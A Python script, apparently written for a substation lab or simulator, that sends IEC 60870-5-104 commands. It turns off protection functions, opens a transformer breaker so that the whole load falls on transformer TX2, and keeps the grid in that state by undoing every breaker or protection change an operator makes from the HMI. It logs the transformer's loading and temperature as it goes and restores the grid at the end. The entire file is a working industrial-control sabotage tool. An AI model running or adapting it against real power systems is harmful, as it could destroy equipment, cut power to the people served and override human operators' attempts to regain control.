#!/usr/bin/env python3
import socket
import struct
import sys
import time

from substation_lib import IEC104Client

PROT = [101, 102, 103, 104, 105]
BRK = [1, 2, 3, 4, 5, 6, 7]
# sabotage target per breaker: True = held OPEN, False = held CLOSED
TARGET_OPEN = {1: False, 2: False, 3: True, 4: False, 5: False, 6: False, 7: False}
ROLE = {1: "source CB1", 2: "source CB2", 3: "TX1 CB3", 4: "TX2 CB4",
        5: "load CB5", 6: "load CB6", 7: "load CB7"}


def _drain(c, t):
    c.sock.settimeout(t)
    s = time.time()
    while time.time() - s < t:
        try:
            r = c.recv_apdu()
        except socket.timeout:
            break
        if r is None:
            break
        if r[0] == "I":
            c._send_s()


def cmd(c, type_id, ioa, state, drain=0.1):
    mask = 0x03 if type_id == 46 else 0x01
    for sel in (True, False):
        q = (0x80 if sel else 0x00) | (state & mask)
        asdu = bytes([type_id, 1, 6, 0]) + struct.pack("<H", c.ca)
        asdu += ioa.to_bytes(3, "little") + bytes([q])
        c._send_i(asdu)
        _drain(c, drain)


def scalar(v):
    for k in ("float", "state", "spi"):
        if k in v:
            return v[k]
    return None


def snapshot(c):
    c.sock.settimeout(1.0)
    s = {}
    for o in c.general_interrogation():
        if o["ioa"] is not None:
            s[o["ioa"]] = scalar(o["value"])
    return s


def assert_sabotage(c, st, t):
    overrides = 0
    for p in PROT:
        if st.get(p) != 0:
            cmd(c, 45, p, 0)
            overrides += 1
            print(f"[{t:6.1f}s] operator re-enabled protection {p} -> re-disabled")
    for b in BRK:
        want_open = TARGET_OPEN[b]
        cur_open = st.get(b) == "OFF"
        if want_open and not cur_open:
            cmd(c, 46, b, 1)
            overrides += 1
            print(f"[{t:6.1f}s] operator reclosed {ROLE[b]} -> re-opened (keep load on TX2)")
        elif not want_open and cur_open:
            cmd(c, 46, b, 2)
            overrides += 1
            print(f"[{t:6.1f}s] operator opened {ROLE[b]} -> re-closed (prevent unloading TX2)")
    return overrides


def main():
    dur = float(sys.argv[1]) if len(sys.argv) > 1 else 120.0
    period = float(sys.argv[2]) if len(sys.argv) > 2 else 0.25

    with IEC104Client() as c:
        base = snapshot(c)
        print(f"baseline  TX2 loading(208)={base.get(208)}  TX2 temp(210)={base.get(210)}\n")

        for p in PROT:
            cmd(c, 45, p, 0, drain=0.3)
        cmd(c, 46, 3, 1, drain=0.3)
        print("sabotage asserted: protections OFF, CB3 open, all other breakers held closed")
        print(f"(TX2 carries all load). full-state hold, polling every {period * 1000:.0f} ms.")
        print("try to save TX2 from the HMI - shed a load, open CB4, reset a protection.\n")
        print("t(s)    TX2_load  TX2_temp   events")

        t0 = time.time()
        last = -1e9
        overrides, reads = 0, []
        while time.time() - t0 < dur:
            cstart = time.time()
            st = snapshot(c)
            reads.append(time.time() - cstart)
            overrides += assert_sabotage(c, st, time.time() - t0)

            if time.time() - last >= 2.0:
                last = time.time()
                t = time.time() - t0
                ev = []
                if st.get(300) != base.get(300):
                    ev.append(f"flag300={st.get(300)}")
                print(f"{t:6.1f}  {str(st.get(208)):>8}  {str(st.get(210)):>8}   {' '.join(ev)}")

            sl = period - (time.time() - cstart)
            if sl > 0:
                time.sleep(sl)

        mean_read = sum(reads) / len(reads) if reads else 0.0
        print(f"\nheld {dur:.0f}s: {overrides} operator corrections overridden | "
              f"GI read mean {mean_read * 1000:.0f} ms (poll target {period * 1000:.0f} ms)")

        print("\nrestoring...")
        ok = False
        for _ in range(6):
            st = snapshot(c)
            for b in BRK:
                if st.get(b) != base.get(b):
                    cmd(c, 46, b, 2, drain=0.3)
            for p in PROT:
                if st.get(p) != base.get(p):
                    cmd(c, 45, p, 1, drain=0.3)
            time.sleep(1.0)
            st = snapshot(c)
            if all(st.get(i) == base.get(i) for i in BRK + PROT):
                ok = True
                break
        print("  restored" if ok else "  NOT fully restored - click RESTORE GRID on the HMI")


if __name__ == "__main__":
    main()
